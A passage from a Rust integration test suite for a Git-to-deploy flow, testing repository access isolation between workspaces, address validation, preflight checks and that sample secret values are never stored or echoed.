//! One-flow Git deploy end to end (spec 083 / H62) on the assembled app, the fake Git host and real
//! Postgres. The seams the flow reads through: the repository reader `sources` fills (anonymous
//! reads of public repositories, connections of the asking workspace only) and the pre-flight fake.
//! The `deploy-flow` plugin: detect on every fixture, plan, the checks of every owner plugin, flows
//! listed and pruned, the public search and the rate limit.

use axum::http::{Method, StatusCode};
use ever_one_core::{OneError, Principal, WorkspaceId};
use ever_one_preflight_api::{Explainers, FailureFacts, NextStep, PreflightChecks, PreflightInput};
use ever_one_vcs_api::{LocatedRepo, ReadCx, RepoLocator, RepoReader, Visibility};
use serde_json::{Value, json};

use super::{App, Client, app, app_with, full_key, keyed, listening, tool, unique};

/// The value every sample variable of `env-sentinel` holds (A-H62-6).
const SENTINEL: &str = "EVER-SENTINEL-H62-a9f3";

/// The fixture app's manifest (its length is what a blob read of it answers).
const PACKAGE_JSON: &str = r#"{"name":"site","scripts":{"start":"node index.js"}}"#;

/// A signed-in owner of a fresh team, and the team's id.
async fn owner(app: &App, tag: &str) -> (Client, WorkspaceId) {
    let mut client = app.sign_in(&unique(tag)).await;
    let (status, team) = client
        .call(
            Method::POST,
            "/v1/teams",
            Some(json!({ "name": format!("Deploy flow {tag}") })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{team}");
    let ws = team["id"].as_str().unwrap().parse().unwrap();
    (client, ws)
}

fn reader_slot(app: &App) -> RepoReader {
    app.assembled
        .composition
        .host
        .resources()
        .get::<RepoReader>()
        .expect("the repository reader slot")
}

/// A repository on the fake host through its route; its name.
async fn fake_repo(client: &mut Client, name: &str, visibility: &str) -> String {
    let (status, body) = client
        .call(
            Method::POST,
            "/v1/vcs-fake/repos",
            Some(json!({
                "name": name,
                "visibility": visibility,
                "files": {
                    "package.json": PACKAGE_JSON,
                    "index.js": "require('http').createServer().listen(3000)",
                    ".env.example": "DATABASE_URL=\nSESSION_SECRET=changeme\n"
                }
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{body}");
    assert_eq!(body["visibility"], visibility);
    name.to_owned()
}

async fn reads(client: &mut Client, repo: &str) -> Value {
    let (status, body) = client
        .call(
            Method::GET,
            &format!("/v1/vcs-fake/calls?owner=fake-org&repo={repo}"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    body["reads"].clone()
}

/// A member's read context: their account in `workspace` (the session is not consulted by the
/// authoriser).
async fn as_member(client: &mut Client, workspace: WorkspaceId) -> ReadCx {
    let (_, me) = client.call(Method::GET, "/v1/auth/me", None).await;
    let account = me["account"]["id"].as_str().unwrap().parse().unwrap();
    ReadCx {
        workspace,
        principal: Principal::Account {
            account,
            session: ever_one_core::SessionId::new(),
        },
    }
}

fn locator(address: String) -> RepoLocator {
    RepoLocator {
        address,
        ..RepoLocator::default()
    }
}

/// A-H62-2's seam: a public repository reads anonymously, a private one through the workspace's own
/// connection, and another workspace's connection is never used — not when the reader looks for
/// one, and not when a caller names it.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn reader() {
    let Some(app) = app().await else { return };
    let tag = ulid::Ulid::new().to_string().to_lowercase()[16..].to_owned();
    let (mut alice, ws_a) = owner(&app, "dfl-alice").await;
    let (mut bob, ws_b) = owner(&app, "dfl-bob").await;
    let (status, con) = alice
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "installation", "installation": "fake-installation" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{con}");
    let con = con["id"].as_str().unwrap().to_owned();
    let public = fake_repo(&mut alice, &format!("dfl-pub-{tag}"), "public").await;
    let private = fake_repo(&mut alice, &format!("dfl-priv-{tag}"), "private").await;
    let reader = reader_slot(&app);
    let ra = as_member(&mut alice, ws_a).await;
    let rb = as_member(&mut bob, ws_b).await;

    // A public repository: bob's workspace has no connection, and reads it anonymously.
    let located = reader
        .locate(
            &rb,
            &locator(format!("https://fake.example/fake-org/{public}")),
        )
        .await
        .unwrap()
        .expect("a public repository is found without a connection");
    assert_eq!(located.connection, None);
    assert_eq!(located.visibility, Visibility::Public);
    assert_eq!(located.default_branch, "main");
    let commit = reader
        .resolve_ref(&rb, &located, "main")
        .await
        .unwrap()
        .unwrap();
    let tree = reader.tree(&rb, &located, &commit, "", 100).await.unwrap();
    assert_eq!(tree.len(), 3, "{tree:?}");
    let manifest = reader
        .blob(&rb, &located, &commit, "package.json", 4_096)
        .await
        .unwrap()
        .unwrap();
    assert!(
        String::from_utf8(manifest)
            .unwrap()
            .contains("node index.js")
    );
    assert_eq!(
        reads(&mut bob, &public).await,
        json!({ "tree": 1, "blob": 1, "bytes": PACKAGE_JSON.len() })
    );

    // A private repository: bob's workspace cannot read it — alice's connection could, and is not
    // used for him. It answers "not found, or private".
    let address = format!("fake:fake-org/{private}");
    assert_eq!(
        reader.locate(&rb, &locator(address.clone())).await.unwrap(),
        None
    );
    // Naming alice's connection does not help: it is not bob's.
    let named = RepoLocator {
        connection: Some(con.clone()),
        ..locator(address.clone())
    };
    assert!(matches!(
        reader.locate(&rb, &named).await,
        Err(OneError::NotFound(_))
    ));
    // Nor does a located repository that names it.
    let forged = LocatedRepo {
        connection: Some(con.clone()),
        visibility: Visibility::Private,
        ..located.clone()
    };
    assert!(matches!(
        reader.tree(&rb, &forged, &commit, "", 10).await,
        Err(OneError::NotFound(_))
    ));

    // The control: alice's workspace reads it through her connection.
    let mine = reader
        .locate(&ra, &locator(address))
        .await
        .unwrap()
        .expect("the workspace's connection reads its private repository");
    assert_eq!(mine.connection.as_deref(), Some(con.as_str()));
    assert_eq!(mine.visibility, Visibility::Private);
    let head = reader
        .resolve_ref(&ra, &mine, "main")
        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        reader.tree(&ra, &mine, &head, "", 100).await.unwrap().len(),
        3
    );
    let branches = reader.branches(&ra, &mine).await.unwrap();
    assert_eq!(branches[0].name, "main");
    // A public repository is read through the workspace's connection when it has one.
    let through = reader
        .locate(
            &ra,
            &locator(format!("https://fake.example/fake-org/{public}")),
        )
        .await
        .unwrap()
        .unwrap();
    assert_eq!(through.connection.as_deref(), Some(con.as_str()));
    assert_eq!(through.visibility, Visibility::Public);

    // The public search lists the public one only (the private one's name matches too).
    let found = reader.search_public(&rb, "fake", &tag, 1).await.unwrap();
    let listed: Vec<&str> = found.iter().map(|r| r.name.as_str()).collect();
    assert!(listed.contains(&public.as_str()), "{listed:?}");
    assert!(!listed.contains(&private.as_str()), "{listed:?}");

    // Addresses: credentials in a URL are refused, an unknown host is named as such.
    for (bad, reason) in [
        (
            format!("https://u:p@fake.example/fake-org/{public}"),
            "address-refused",
        ),
        (
            "https://example.com/acme/site".to_owned(),
            "unknown-address",
        ),
        ("nohost:acme/site".to_owned(), "unknown-address"),
        // A query (a token in `?private_token=`) is refused, as is a fragment.
        (
            format!("https://fake.example/fake-org/{public}?private_token=glpat-x"),
            "address-refused",
        ),
        (format!("fake:fake-org/{public}#x"), "address-refused"),
    ] {
        match reader.locate(&rb, &locator(bad.clone())).await {
            Err(OneError::Invalid(why)) => assert!(why.starts_with(reason), "{bad}: {why}"),
            other => panic!("{bad}: {other:?}"),
        }
    }

    // The workspace's connections serve only a principal that may read them (`sources:read`). A key
    // scoped to anything else (here `teams:read`, or the deploy flow's `deploy-flow:read`) reads
    // anonymously: the private repository is "not found, or private", and naming the connection is
    // refused; alice herself (the control above) reads it through the connection.
    let (status, issued) = alice
        .call(
            Method::POST,
            "/v1/account/api-keys",
            Some(json!({ "name": "no-sources", "scopes": ["teams:read"] })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{issued}");
    let scoped = ReadCx {
        workspace: ws_a,
        principal: Principal::ApiKey {
            account: ra.principal.account().unwrap(),
            workspace: ws_a,
            key: issued["id"].as_str().unwrap().to_owned(),
            team_sso: false,
        },
    };
    let address = format!("fake:fake-org/{private}");
    assert_eq!(
        reader
            .locate(&scoped, &locator(address.clone()))
            .await
            .unwrap(),
        None
    );
    let named = RepoLocator {
        connection: Some(con.clone()),
        ..locator(address.clone())
    };
    assert!(matches!(
        reader.locate(&scoped, &named).await,
        Err(OneError::Forbidden(_))
    ));
    assert!(matches!(
        reader.tree(&scoped, &mine, &head, "", 10).await,
        Err(OneError::Forbidden(_))
    ));

    // When the workspace's connection fails and the anonymous read finds nothing, the connection's
    // failure is the answer, not "not found" (the host is down for it); once it answers again, the
    // repository is found (the control).
    let (status, body) = alice
        .call(
            Method::POST,
            "/v1/vcs-fake/unavailable",
            Some(json!({ "owner": "fake-org", "repo": private })),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    assert!(matches!(
        reader.locate(&ra, &locator(address.clone())).await,
        Err(OneError::Upstream { .. })
    ));
    alice
        .call(
            Method::POST,
            "/v1/vcs-fake/unavailable",
            Some(json!({ "owner": "fake-org", "repo": private, "revoked": false })),
        )
        .await;
    assert!(
        reader
            .locate(&ra, &locator(address))
            .await
            .unwrap()
            .is_some()
    );
}

/// Two providers of the contract, the fake's half: findings and explanations scripted through the
/// fake's routes reach the slots every plugin runs.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn preflight_fake_scripts_findings_and_explanations() {
    let Some(app) = app_with(
        "http://localhost:8970",
        json!({ "preflight-fake": { "enabled": true } }),
    )
    .await
    else {
        return;
    };
    let (mut alice, ws) = owner(&app, "dfl-preflight").await;
    let other = WorkspaceId::new();
    let resources = app.assembled.composition.host.resources();
    let checks = resources.get::<PreflightChecks>().unwrap();
    let explainers = resources.get::<Explainers>().unwrap();
    let input = |ws| PreflightInput::new(ws, Principal::Anonymous);
    assert!(
        checks.run(&input(ws)).await.is_empty(),
        "nothing scripted yet"
    );

    let (status, body) = alice
        .call(
            Method::POST,
            "/v1/preflight-fake/findings",
            Some(json!({
                "check": "target.ready",
                "workspace": ws.to_string(),
                "findings": [{ "code": "target.cannot_run", "level": "blocker",
                               "subject": "tgt_x", "fix": "pick another target",
                               "next": "pick_target" }]
            })),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let found = checks.run(&input(ws)).await;
    assert_eq!(found.len(), 1, "{found:?}");
    assert_eq!(found[0].code, "target.cannot_run");
    assert_eq!(found[0].check, "target.ready");
    assert!(found[0].is_blocker());
    assert!(
        checks.run(&input(other)).await.is_empty(),
        "another workspace"
    );

    // A malformed script is refused.
    let (status, body) = alice
        .call(
            Method::POST,
            "/v1/preflight-fake/findings",
            Some(json!({ "check": "Not An Id", "findings": [] })),
        )
        .await;
    assert_eq!(status, StatusCode::BAD_REQUEST, "{body}");

    let facts = FailureFacts {
        phase: "start".into(),
        message: "Error: listen EADDRINUSE :::3000".into(),
        ..FailureFacts::default()
    };
    assert!(
        explainers.explain(&facts).await.is_none(),
        "nothing scripted yet"
    );
    let (status, body) = alice
        .call(
            Method::POST,
            "/v1/preflight-fake/explanations",
            Some(
                json!({ "message_contains": "EADDRINUSE", "cause": "the port is taken",
                         "fix": "choose another port", "next": "change_port" }),
            ),
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let explained = explainers.explain(&facts).await.unwrap();
    assert_eq!(explained.next, NextStep::ChangePort);
    assert_eq!(explained.explainer, "preflight-fake");
}

// ── The plugin — detect, plan, get, list, search, prune ─────────────────────────────────────

/// The fixture corpus the deploy flow detects (plan §11).
fn fixture_dir(name: &str) -> std::path::PathBuf {
    std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../plugins/deploy-flow/fixtures/repos")
        .join(name)
}

/// Loads a fixture into the fake host under a fresh name; its `host:owner/name` address.
fn load(name: &str, visibility: Visibility) -> String {
    let files = ever_one_plugin_vcs_fake::scripted::load_fixture(&fixture_dir(name)).unwrap();
    let repo = format!(
        "{name}-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, visibility)
        .unwrap();
    format!("fake:fake-org/{repo}")
}

async fn detect(client: &mut Client, body: Value) -> (StatusCode, Value) {
    client
        .call(Method::POST, "/v1/deploy-flow/detect", Some(body))
        .await
}

async fn plan(client: &mut Client, body: Value) -> Value {
    let (status, out) = client
        .call(Method::POST, "/v1/deploy-flow/plans", Some(body))
        .await;
    assert_eq!(status, StatusCode::OK, "{out}");
    out
}

/// Rows per table of every plugin schema but the deploy flow's, for one workspace.
async fn rows_of(pool: &sqlx::PgPool, ws: WorkspaceId) -> std::collections::BTreeMap<String, i64> {
    let tables: Vec<(String, String)> = sqlx::query_as(
        "SELECT table_schema, table_name FROM information_schema.columns
          WHERE table_schema LIKE 'p\\_%' AND table_schema <> 'p_deploy_flow'
            AND column_name = 'workspace_id'
          ORDER BY 1, 2",
    )
    .fetch_all(pool)
    .await
    .unwrap();
    let mut out = std::collections::BTreeMap::new();
    for (schema, table) in tables {
        let count: i64 = sqlx::query_scalar(sqlx::AssertSqlSafe(format!(
            "SELECT count(*) FROM {schema}.{table} WHERE workspace_id = $1"
        )))
        .bind(ws.to_string())
        .fetch_one(pool)
        .await
        .unwrap();
        out.insert(format!("{schema}.{table}"), count);
    }
    out
}

fn codes(findings: &Value) -> Vec<String> {
    findings
        .as_array()
        .into_iter()
        .flatten()
        .map(|f| f["code"].as_str().unwrap_or_default().to_owned())
        .collect()
}

/// A branch can gain a private App document after an ordinary Git flow is approved.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn app_document_added_while_the_program_waits_prevents_a_generic_build() {
    let Some(app) = app().await else { return };
    let (mut owner, _) = owner(&app, "dfl-late-document").await;
    let target = target_of(&mut owner, "dfl-late-document").await;
    let files =
        ever_one_plugin_vcs_fake::scripted::load_fixture(&fixture_dir("express-api")).unwrap();
    let name = project_name("late-doc");
    let host = ever_one_plugin_vcs_fake::scripted::FakeHost::new();
    let repo = host
        .fake()
        .put_repo("fake-org", &name, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{name}");
    let flow = start_flow(&mut owner, &address, &target, &project_name("doc-app")).await;
    host.fake()
        .commit_to(
            &repo,
            "main",
            &std::collections::BTreeMap::from([(
                ".works/works.yml".into(),
                Some("kind: app\nname: paper\nspec:\n  appSpecVersion: 2\n".into()),
            )]),
            "Declare private App",
        )
        .unwrap();
    let (status, steps) = drive(&app, &flow).await;
    assert_eq!(status, "failed", "{steps:?}");
    let step = steps.iter().find(|s| s["op"] == "deploy").unwrap();
    assert_eq!(step["state"], "failed", "{step}");
    assert!(step["object"].is_null());
    assert!(
        step["error"].as_str().unwrap().contains(".works/works.yml"),
        "{step}"
    );
}

/// An App with its own access policy cannot be exposed by picking another builder.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn app_document_precedes_the_generic_build_and_blocks_creation() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-document").await;
    let (status, _) = alice.call(Method::GET, "/v1/compute/targets", None).await;
    assert_eq!(status, StatusCode::OK);
    let before = rows_of(pool, ws).await;
    let repo = format!("paper-{}", ulid::Ulid::new().to_string().to_lowercase());
    let mut files =
        ever_one_plugin_vcs_fake::scripted::load_fixture(&fixture_dir("dockerfile-app")).unwrap();
    let text = "version: 2\nkind: app\nname: paper\nspec:\n  appSpecVersion: 2\n  runtime:\n    form: static\n    static:\n      dir: public\n      notFound: 404\n# never-store-this-value\n";
    files.insert(".works/works.yml".into(), text.into());
    files.insert(
        "compose.yml".into(),
        "services: { paper: {image: never-read} }".into(),
    );
    files.insert("wrangler.toml".into(), "account_id = 'never-retain'".into());
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{repo}");
    let (status, detected) = detect(&mut alice, json!({"repository":address})).await;
    assert_eq!(status, StatusCode::CREATED, "{detected}");
    let d = &detected["detection"];
    let flow = detected["flow"].as_str().unwrap();
    assert_eq!(
        d["app_document"]["detected"],
        json!(["app", "v2", "static"]),
        "{d}"
    );
    assert_eq!(d["app_document"]["public_default"], false);
    assert_eq!(d["app_document"]["guessed"], json!([]));
    assert_eq!(d["app_document"]["targets_that_fit"], json!([]));
    assert_eq!(d["read"]["files"], 1);
    assert_eq!(d["read"]["bytes"], text.len());
    assert_eq!(d["builder"], Value::Null);
    assert_eq!(d["compatibility"]["checked"], false);
    assert!(!d.to_string().contains("never-"));
    let (status, targets) = alice
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/flows/{flow}/targets"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{targets}");
    assert_eq!(targets["targets"], json!([]));
    let blocked = plan(
        &mut alice,
        json!({"flow":flow, "builder":"dockerfile", "port":8080}),
    )
    .await;
    assert_eq!(blocked["blocked"], true, "{blocked}");
    assert_eq!(blocked["operations"], json!([]));
    assert_eq!(blocked["next_actions"], json!([]));
    let blockers = codes(&blocked["findings"]);
    assert!(blockers.contains(&"app_document.required".to_owned()));
    assert!(blockers.contains(&"two_documents".to_owned()));
    let (status, refused) = create(
        &mut alice,
        json!({"flow":flow,"plan_hash":blocked["plan_hash"]}),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{refused}");
    assert_eq!(refused["reason"], "plan_blocked");
    let (status, view) = alice
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(status, StatusCode::OK);
    assert!(!view.to_string().contains("never-"));
    assert_eq!(rows_of(pool, ws).await, before);
}

/// A-H62-1: detect answers the documented shape on every fixture, reads within its bounds, and
/// creates no row of the workspace outside the flow's own record; creating a project (the control)
/// does change the counts.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn detect_answers_every_fixture_within_its_bounds_and_creates_nothing() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-detect").await;
    // Billing opens a workspace's account on its first read of the plan (any target listing
    // does): read once so the baseline has it; the flow itself must add nothing after that.
    let (status, _) = alice.call(Method::GET, "/v1/compute/targets", None).await;
    assert_eq!(status, StatusCode::OK);
    let before = rows_of(pool, ws).await;
    let names = [
        "compose-stack",
        "django-app",
        "dockerfile-app",
        "env-sentinel",
        "express-api",
        "fastapi-app",
        "go-service",
        "html-site",
        "many-manifests",
        "nextjs-app",
        "pnpm-monorepo",
        "unknown-layout",
        "vite-spa",
    ];
    let mut flows = Vec::new();
    for name in names {
        let address = load(name, Visibility::Public);
        // Typed as a URL: the flow keeps the located `host:owner/name`, never the address as typed.
        let typed = format!(
            "https://fake.example/fake-org/{}",
            address.trim_start_matches("fake:fake-org/")
        );
        let (status, out) = detect(&mut alice, json!({ "repository": typed })).await;
        assert_eq!(status, StatusCode::CREATED, "{name}: {out}");
        let got = &out["detection"];
        let want: Value = serde_json::from_str(
            &std::fs::read_to_string(
                fixture_dir(name)
                    .join("../../expected")
                    .join(format!("{name}.json")),
            )
            .unwrap(),
        )
        .unwrap();
        for field in [
            "kind",
            "builder",
            "framework",
            "port",
            "variables",
            "wants",
            "roots",
            "monorepo",
            "plan",
        ] {
            assert_eq!(got[field], want[field], "{name}: {field}");
        }
        // The detector's next actions, but a stack's: its primary leaves no port to pick, so the
        // detector's `pick_port` goes.
        let mut next = want["next_actions"].clone();
        if got["primary"].is_string()
            && let Some(list) = next.as_array_mut()
        {
            list.retain(|v| v != "pick_port");
        }
        assert_eq!(got["next_actions"], next, "{name}: next_actions");
        assert_eq!(
            got["primary"].is_string(),
            name == "compose-stack",
            "{name}: only the stack has a primary"
        );
        assert_eq!(got["found"], true, "{name}");
        assert_eq!(got["source"]["visibility"], "public", "{name}");
        // The flow keeps the located address, never the address as typed.
        let flow = out["flow"].as_str().unwrap();
        let (_, kept) = alice
            .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
            .await;
        assert_eq!(kept["status"], "detected");
        assert_eq!(kept["input"]["repository"], address.as_str(), "{name}");
        assert_ne!(kept["input"]["repository"], typed.as_str(), "{name}");
        flows.push((name, flow.to_owned(), out));
        // The read bounds, counted by the host.
        let repo = address.rsplit('/').next().unwrap();
        let reads = reads(&mut alice, repo).await;
        assert_eq!(reads["tree"], 1, "{name}: one listing");
        assert!(reads["blob"].as_u64().unwrap() <= 40, "{name}: {reads}");
        assert!(
            reads["bytes"].as_u64().unwrap() <= 2 * 1024 * 1024,
            "{name}: {reads}"
        );
    }
    assert_eq!(
        rows_of(pool, ws).await,
        before,
        "detect created rows outside its flow"
    );
    // Planning creates nothing either, and no value of the sample file is stored or answered (the
    // names are: the control).
    for (name, flow, detected) in &flows {
        let planned = plan(&mut alice, json!({ "flow": flow })).await;
        if *name == "env-sentinel" {
            let (_, got) = alice
                .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
                .await;
            let (_, listed) = alice
                .call(Method::GET, "/v1/deploy-flow/flows?limit=100", None)
                .await;
            let stored: Vec<String> = sqlx::query_scalar(
                "SELECT row_to_json(f)::text FROM p_deploy_flow.flows f WHERE id = $1
                 UNION ALL SELECT row_to_json(s)::text FROM p_deploy_flow.steps s WHERE flow_id = $1
                 UNION ALL SELECT row_to_json(v)::text FROM p_deploy_flow.pending_values v
                            WHERE flow_id = $1",
            )
            .bind(flow)
            .fetch_all(pool)
            .await
            .unwrap();
            let stored = stored.join(
                "
",
            );
            assert!(
                !listed.to_string().contains(SENTINEL),
                "the list carries the sentinel"
            );
            for (what, text) in [
                ("detect", detected.to_string()),
                ("plan", planned.to_string()),
                ("get", got.to_string()),
                ("stored row", stored),
            ] {
                assert!(!text.contains(SENTINEL), "{what} carries the sentinel");
                assert!(
                    text.contains("API_TOKEN"),
                    "the control: {what} names the variable"
                );
            }
        }
    }
    assert_eq!(
        rows_of(pool, ws).await,
        before,
        "plan created rows outside its flow"
    );
    // The control: a project created in the workspace changes the counts.
    let (status, project) = alice
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": "dfl-control", "kind": "app" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{project}");
    assert_ne!(rows_of(pool, ws).await, before);
}

/// A-H62-2: a private repository answers `connect_git` and plans no operation; read through a
/// token connection of the workspace (the control), it is found.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_private_repository_asks_for_a_connection_and_plans_nothing() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-private").await;
    let address = load("private-app", Visibility::Private);
    let (status, out) = detect(&mut alice, json!({ "repository": address })).await;
    assert_eq!(status, StatusCode::CREATED, "{out}");
    assert_eq!(out["detection"]["found"], false);
    assert_eq!(out["detection"]["next_actions"], json!(["connect_git"]));
    let planned = plan(&mut alice, json!({ "flow": out["flow"] })).await;
    assert_eq!(planned["operations"], json!([]));
    assert!(
        codes(&planned["findings"]).contains(&"source.private".to_owned()),
        "{planned}"
    );
    assert_eq!(planned["next_actions"][0], "connect_git");
    assert_eq!(planned["blocked"], true);
    // The control: through the workspace's own token connection it is found.
    let (status, con) = alice
        .call(
            Method::POST,
            "/v1/sources/connections",
            Some(json!({ "host": "fake", "kind": "token", "token": format!("tok-{}", ulid::Ulid::new()) })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{con}");
    let (_, out) = detect(&mut alice, json!({ "repository": address })).await;
    assert_eq!(out["detection"]["found"], true, "{out}");
    assert_eq!(out["detection"]["source"]["visibility"], "private");
    // Read through the connection picked (the screen's "Your repositories"), and the plan registers
    // push to deploy.
    let connection = con["id"].as_str().unwrap();
    let (status, through) = detect(
        &mut alice,
        json!({ "repository": address, "connection": connection }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{through}");
    assert_eq!(
        through["detection"]["source"]["connection"], connection,
        "{through}"
    );
    let planned = plan(&mut alice, json!({ "flow": through["flow"] })).await;
    assert!(
        planned["operations"]
            .as_array()
            .unwrap()
            .iter()
            .any(|o| o["op"] == "register_trigger" && o["input"]["auto"] == "push"),
        "{planned}"
    );
}

/// Each check's code fires through REST on its case, and a healthy plan has no blocker (the
/// control).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn every_check_fires_on_its_case_and_a_healthy_plan_has_no_blocker() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-checks").await;
    // No target yet: `target.missing`; a required variable without a value:
    // `variable.required_empty`.
    let nextjs = load("nextjs-app", Visibility::Public);
    let planned = plan(&mut alice, json!({ "repository": nextjs })).await;
    let found = codes(&planned["findings"]);
    assert!(found.contains(&"target.missing".to_owned()), "{planned}");
    assert!(
        found.contains(&"variable.required_empty".to_owned()),
        "{planned}"
    );
    assert_eq!(planned["blocked"], true);
    // A target of the workspace, then the healthy control: no blocker.
    let (status, target) = alice
        .call(
            Method::POST,
            "/v1/compute/targets",
            Some(json!({ "kind": "fake", "name": "dfl-target" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{target}");
    let target = target["id"].as_str().unwrap().to_owned();
    let express = load("express-api", Visibility::Public);
    let healthy = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": "dfl-healthy" }),
    )
    .await;
    let blockers: Vec<&Value> = healthy["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["level"] == "blocker")
        .collect();
    assert!(blockers.is_empty(), "{healthy}");
    assert_eq!(healthy["blocked"], false);
    // An unknown target: `target.missing` naming it.
    let unknown = plan(
        &mut alice,
        json!({ "repository": express, "target": "tgt_01ZZZZZZZZZZZZZZZZZZZZZZZZ" }),
    )
    .await;
    assert!(codes(&unknown["findings"]).contains(&"target.missing".to_owned()));
    // A taken name in an existing project: `name.taken`.
    let (status, project) = alice
        .call(
            Method::POST,
            "/v1/projects",
            Some(json!({ "name": "dfl-taken", "kind": "app" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{project}");
    let slug = project["slug"].as_str().unwrap().to_owned();
    let (status, res) = alice
        .call(
            Method::POST,
            "/v1/resources",
            Some(
                json!({ "project": slug, "environment": "production", "kind": "app",
                         "name": "web", "spec": { "image": "ghcr.io/acme/web:1" } }),
            ),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{res}");
    let taken = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": slug, "name": "web" }),
    )
    .await;
    assert!(
        codes(&taken["findings"]).contains(&"name.taken".to_owned()),
        "{taken}"
    );
    assert_eq!(taken["names"]["project_exists"], true);
    // The database the plan creates beside the app (`<name>-db`) may not take a name either;
    // another name is free (the control).
    let (status, res) = alice
        .call(
            Method::POST,
            "/v1/resources",
            Some(
                json!({ "project": slug, "environment": "production", "kind": "database",
                         "name": "api-db", "spec": { "engine": "postgres" } }),
            ),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{res}");
    let db_taken = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": slug, "name": "api" }),
    )
    .await;
    let taken_names: Vec<&str> = db_taken["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["code"] == "name.taken")
        .map(|f| f["subject"].as_str().unwrap())
        .collect();
    assert_eq!(taken_names, ["api-db"], "{db_taken}");
    let db_free = plan(
        &mut alice,
        json!({ "repository": express, "target": target, "project": slug, "name": "api2" }),
    )
    .await;
    assert!(!codes(&db_free["findings"]).contains(&"name.taken".to_owned()));
    // A ref the repository does not have: `source.ref_missing`.
    let missing_ref = plan(
        &mut alice,
        json!({ "repository": express, "ref": "no-such-branch" }),
    )
    .await;
    assert!(codes(&missing_ref["findings"]).contains(&"source.ref_missing".to_owned()));
    // A key that may plan but not create: `permission.missing` names what it lacks.
    let (status, issued) = alice
        .call(
            Method::POST,
            "/v1/account/api-keys",
            Some(json!({ "name": "plan-only", "scopes": ["deploy-flow:read"] })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{issued}");
    let mut robot = app.client();
    robot.bearer = Some(issued["key"].as_str().unwrap().to_owned());
    let limited = plan(
        &mut robot,
        json!({ "repository": express, "target": target }),
    )
    .await;
    assert!(
        codes(&limited["findings"]).contains(&"permission.missing".to_owned()),
        "{limited}"
    );
    // A key that may not read targets or resources learns nothing about them from the checks (the
    // owner's plans above, the controls, did).
    let blind = plan(
        &mut robot,
        json!({ "repository": express, "target": "tgt_01ZZZZZZZZZZZZZZZZZZZZZZZZ",
                "project": slug, "name": "web" }),
    )
    .await;
    let seen = codes(&blind["findings"]);
    assert!(
        !seen
            .iter()
            .any(|c| c.starts_with("target.") || c == "name.taken"),
        "{blind}"
    );
}

/// What `GET /v1/deploy-flow/flows/{flow}/targets` says `target` lacks, by item.
fn lacks_of(listed: &Value, target: &str) -> Vec<String> {
    let found = listed["targets"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["id"] == target)
        .unwrap_or_else(|| panic!("{target} is listed: {listed}"));
    found["lacks"]
        .as_array()
        .unwrap()
        .iter()
        .map(|l| l["item"].as_str().unwrap().to_owned())
        .collect()
}

/// Each target the team can use, with what it lacks for the flow's deploy, before one is chosen
/// (`deploy-flow.targets`). An app with a port is routed, so it lacks public ingress on a target
/// without it; the target with public ingress is the control. The chosen target's lacks in the
/// detection are the same answer. A flow of no one here is not found. (A worker, an app with no
/// port, lacks nothing there: `detect.rs`'s unit test, and
/// `a_dockerfile_with_no_expose_plans_a_worker_with_no_route`.)
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn each_target_says_what_it_lacks_for_the_flow_before_one_is_chosen() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-targets").await;
    let mut target = async |name: &str, ingress: bool, build: bool| -> String {
        let mut capabilities = json!({ "public_ingress": ingress });
        if build {
            capabilities["build"] = json!({ "engine": "fake" });
        }
        let (status, made) = alice
